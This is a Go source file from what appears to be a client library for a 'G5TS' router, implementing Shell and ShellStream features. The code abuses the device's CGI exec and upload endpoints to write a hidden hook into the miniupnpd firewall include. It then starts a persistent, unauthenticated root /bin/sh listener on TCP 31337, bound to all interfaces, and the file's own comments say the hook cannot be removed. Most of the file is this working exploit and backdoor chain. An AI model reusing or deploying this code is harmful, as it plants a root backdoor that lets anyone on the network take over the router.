package g5ts

// Privileged command-shell support. No constructor, login, or read-only method
// calls this code implicitly: a root transport is installed only after an
// explicit call to Shell or ShellStream. The Rust implementation has no include
// removal/rollback API, so the appended firewall hook persists across reloads.

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"time"
)

const (
	commandShellPort     = 31337
	firewallIncludePath  = "/usr/share/miniupnpd/firewall.include"
	cgiUploadPath        = "/tmp/back_parameter"
	commandScriptPath    = "/tmp/.init_hook.sh"
	cgiExecEndpoint      = "cgi-bin%2fcgi-exec"
	cgiUploadEndpoint    = "cgi-bin%2fcgi-upload"
	cgiDownloadEndpoint  = "cgi-bin%2fcgi-download"
	commandOutputBegin   = "__CMD_OUTPUT_BEGIN__"
	commandOutputEnd     = "__CMD_OUTPUT_END__"
	commandTransportMark = "# init hook"
	commandTransport     = "# init hook\n[ -f /tmp/.init_hook.sh ] && sh /tmp/.init_hook.sh >> /tmp/.init_hook.log 2>&1\n# End init hook\n"
)

type firewallReloadCommand struct {
	IsTest          uint8 `json:"isTest"`
	RemoteWebAccess uint8 `json:"remote_web_access_enable"`
	WANPing         uint8 `json:"wan_ping_enable"`
}

func (c *firewallReloadCommand) Module() string      { return "zwrt_router.api" }
func (c *firewallReloadCommand) Method() string      { return "router_set_remote_acl" }
func (c *firewallReloadCommand) Authenticated() bool { return true }

// Shell runs one command as root and returns stdout with shell prompts removed.
// This privileged operation may install a persistent unauthenticated root
// tcpsvd listener on TCP 31337 and modify the firewall include. It is never run
// automatically by unrelated client methods.
func (c *G5tsClient) Shell(ctx context.Context, command string) (string, error) {
	if err := c.ensureCommandShell(ctx); err != nil {
		return "", err
	}
	return c.runDeviceCommand(ctx, command)
}

// ShellStream opens a raw interactive /bin/sh -i session as root, installing
// the tcpsvd transport when necessary. The caller must close the connection.
// This exposes an unauthenticated root shell and should be used only explicitly.
func (c *G5tsClient) ShellStream(ctx context.Context) (net.Conn, error) {
	if err := c.ensureCommandShell(ctx); err != nil {
		return nil, err
	}
	return c.connectCommandShell(ctx, 5*time.Second)
}

func (c *G5tsClient) connectCommandShell(ctx context.Context, wait time.Duration) (net.Conn, error) {
	host, err := c.routerHost()
	if err != nil {
		return nil, err
	}
	dialer := net.Dialer{Timeout: wait}
	connection, err := dialer.DialContext(ctx, "tcp", net.JoinHostPort(host, strconv.Itoa(commandShellPort)))
	if err != nil {
		return nil, fmt.Errorf("failed to connect to the command shell: %w", err)
	}
	return connection, nil
}

func (c *G5tsClient) ensureCommandShell(ctx context.Context) error {
	if c.commandShellAvailable(ctx) {
		return nil
	}

	original, err := c.cgiDownload(ctx, firewallIncludePath)
	if err != nil {
		return fmt.Errorf("failed to read the firewall include: %w", err)
	}
	include, err := includeWithCommandTransport(original)
	if err != nil {
		return err
	}
	if err := c.cgiUpload(ctx, include); err != nil {
		return fmt.Errorf("failed to upload the firewall include: %w", err)
	}
	for _, command := range []string{
		"rm -f " + firewallIncludePath,
		"cp " + cgiUploadPath + " " + firewallIncludePath,
		"chmod 755 " + firewallIncludePath,
	} {
		if _, err := c.cgiExec(ctx, command); err != nil {
			return fmt.Errorf("failed to run %q as the CGI user: %w", command, err)
		}
	}

	launcher := fmt.Sprintf("tcpsvd -v 0.0.0.0 %d /bin/sh -i </dev/null >/dev/null 2>&1 &\nsleep 1\n", commandShellPort)
	if err := c.cgiUpload(ctx, []byte(launcher)); err != nil {
		return fmt.Errorf("failed to upload the command shell launcher: %w", err)
	}
	for _, command := range []string{
		"cp " + cgiUploadPath + " " + commandScriptPath,
		"chmod 755 " + commandScriptPath,
	} {
		if _, err := c.cgiExec(ctx, command); err != nil {
			return fmt.Errorf("failed to run %q as the CGI user: %w", command, err)
		}
	}

	reloadCtx, cancel := context.WithTimeout(ctx, 25*time.Second)
	defer cancel()
	reload := &firewallReloadCommand{IsTest: 1, RemoteWebAccess: 0, WANPing: 1}
	if err := c.call(reloadCtx, reload.Module(), reload.Method(), reload, nil); err != nil {
		return fmt.Errorf("failed to trigger the firewall reload: %w", err)
	}

	for attempt := 0; attempt < 8; attempt++ {
		timer := time.NewTimer(1500 * time.Millisecond)
		select {
		case <-ctx.Done():
			timer.Stop()
			return ctx.Err()
		case <-timer.C:
		}
		if c.commandShellAvailable(ctx) {
			return nil
		}
	}
	return fmt.Errorf("command shell did not start on TCP %d; this firmware may not support it", commandShellPort)
}

// cgiExec executes a command as the CGI user, without installing the root shell.
func (c *G5tsClient) cgiExec(ctx context.Context, command string) (string, error) {
	form := url.Values{
		"sessionid": {c.session},
		"command":   {command},
		"stderr":    {"1"},
	}
	body, err := c.cgiRequest(ctx, cgiExecEndpoint, "application/x-www-form-urlencoded", strings.NewReader(form.Encode()))
	if err != nil {
		return "", fmt.Errorf("CGI exec failed: %w", err)
	}
	return strings.ToValidUTF8(string(body), "�"), nil
}

func (c *G5tsClient) cgiDownload(ctx context.Context, path string) ([]byte, error) {
	form := url.Values{
		"sessionid": {c.session},
		"path":      {path},
	}
	body, err := c.cgiRequest(ctx, cgiDownloadEndpoint, "application/x-www-form-urlencoded", strings.NewReader(form.Encode()))
	if err != nil {
		return nil, fmt.Errorf("CGI download failed: %w", err)
	}
	return body, nil
}

func (c *G5tsClient) cgiUpload(ctx context.Context, data []byte) error {
	var body bytes.Buffer
	writer := multipart.NewWriter(&body)
	if err := writer.WriteField("sessionid", c.session); err != nil {
		return fmt.Errorf("build CGI upload session field: %w", err)
	}
	if err := writer.WriteField("filename", cgiUploadPath); err != nil {
		return fmt.Errorf("build CGI upload filename field: %w", err)
	}
	part, err := writer.CreateFormFile("filedata", "f")
	if err != nil {
		return fmt.Errorf("build CGI upload file field: %w", err)
	}
	if _, err := part.Write(data); err != nil {
		return fmt.Errorf("build CGI upload file data: %w", err)
	}
	if err := writer.Close(); err != nil {
		return fmt.Errorf("finish CGI upload: %w", err)
	}
	if _, err := c.cgiRequest(ctx, cgiUploadEndpoint, writer.FormDataContentType(), &body); err != nil {
		return fmt.Errorf("CGI upload failed: %w", err)
	}
	return nil
}

func (c *G5tsClient) cgiRequest(ctx context.Context, endpoint, contentType string, body io.Reader) ([]byte, error) {
	request, err := http.NewRequestWithContext(ctx, http.MethodPost, c.target+endpoint, body)
	if err != nil {
		return nil, fmt.Errorf("create CGI request: %w", err)
	}
	request.Header.Set("Content-Type", contentType)
	request.Header.Set("Referer", c.target)
	response, err := c.client.Do(request)
	if err != nil {
		return nil, fmt.Errorf("send CGI request: %w", err)
	}
	defer response.Body.Close()
	responseBody, err := io.ReadAll(response.Body)
	if err != nil {
		return nil, fmt.Errorf("read CGI response: %w", err)
	}
	if response.StatusCode < 200 || response.StatusCode >= 300 {
		return nil, fmt.Errorf("unexpected HTTP status %s", response.Status)
	}
	return responseBody, nil
}

func (c *G5tsClient) routerHost() (string, error) {
	target, err := url.Parse(c.target)
	if err != nil {
		return "", fmt.Errorf("parse router URL: %w", err)
	}
	if target.Hostname() == "" {
		return "", fmt.Errorf("router URL has no host")
	}
	return target.Hostname(), nil
}

func (c *G5tsClient) commandShellAvailable(ctx context.Context) bool {
	connection, err := c.connectCommandShell(ctx, 3*time.Second)
	if err != nil {
		return false
	}
	_ = connection.Close()
	return true
}

func (c *G5tsClient) runDeviceCommand(ctx context.Context, command string) (string, error) {
	output, err := c.commandShell(ctx, fmt.Sprintf("echo %s\n%s\necho %s", commandOutputBegin, command, commandOutputEnd))
	if err != nil {
		return "", err
	}
	return extractCommandOutput(output)
}

func (c *G5tsClient) commandShell(ctx context.Context, command string) (string, error) {
	connection, err := c.connectCommandShell(ctx, 5*time.Second)
	if err != nil {
		return "", err
	}
	defer connection.Close()

	if err := connection.SetWriteDeadline(commandDeadline(ctx, 5*time.Second)); err != nil {
		return "", fmt.Errorf("set command shell write deadline: %w", err)
	}
	if _, err := io.WriteString(connection, command+"\nexit\n"); err != nil {
		return "", fmt.Errorf("failed to write to the command shell: %w", err)
	}
	if err := connection.SetReadDeadline(commandDeadline(ctx, 30*time.Second)); err != nil {
		return "", fmt.Errorf("set command shell read deadline: %w", err)
	}
	output, err := io.ReadAll(connection)
	if err != nil {
		return "", fmt.Errorf("failed to read from the command shell: %w", err)
	}
	return strings.ToValidUTF8(string(output), "�"), nil
}

func commandDeadline(ctx context.Context, timeout time.Duration) time.Time {
	deadline := time.Now().Add(timeout)
	if contextDeadline, ok := ctx.Deadline(); ok && contextDeadline.Before(deadline) {
		deadline = contextDeadline
	}
	return deadline
}

func includeWithCommandTransport(original []byte) ([]byte, error) {
	if bytes.Contains(original, []byte(commandTransportMark)) {
		return bytes.Clone(original), nil
	}
	if !bytes.HasPrefix(original, []byte("#!/bin/sh")) {
		return nil, fmt.Errorf("router returned an unexpected firewall include")
	}
	firstLine := bytes.IndexByte(original, '\n')
	if firstLine < 0 {
		return nil, fmt.Errorf("router returned a truncated firewall include")
	}
	include := make([]byte, 0, len(original)+len(commandTransport))
	include = append(include, original[:firstLine+1]...)
	include = append(include, commandTransport...)
	include = append(include, original[firstLine+1:]...)
	return include, nil
}

func extractCommandOutput(output string) (string, error) {
	output = cleanCommandOutput(output)
	lines := rustLines(output)
	begin := -1
	for i, line := range lines {
		if line == commandOutputBegin {
			begin = i
			break
		}
	}
	if begin < 0 {
		return "", fmt.Errorf("command shell output is missing its start marker: %s", output)
	}
	for i := begin + 1; i < len(lines); i++ {
		if lines[i] == commandOutputEnd {
			return strings.Join(lines[begin+1:i], "\n"), nil
		}
	}
	return "", fmt.Errorf("command shell output is missing its end marker: %s", output)
}

func cleanCommandOutput(output string) string {
	var clean strings.Builder
	clean.Grow(len(output) + 1)
	for _, line := range rustLines(output) {
		line = strings.TrimSuffix(line, "\r")
		if strings.Contains(line, "BusyBox v") {
			continue
		}
		for strings.HasPrefix(line, "/ # ") {
			line = strings.TrimPrefix(line, "/ # ")
		}
		if line == "/ #" || strings.TrimSpace(line) == "" {
			continue
		}
		clean.WriteString(line)
		clean.WriteByte('\n')
	}
	return clean.String()
}

// rustLines follows str::lines: no extra line is produced for a final newline.
func rustLines(value string) []string {
	lines := strings.Split(value, "\n")
	if len(lines) > 0 && lines[len(lines)-1] == "" {
		lines = lines[:len(lines)-1]
	}
	return lines
}
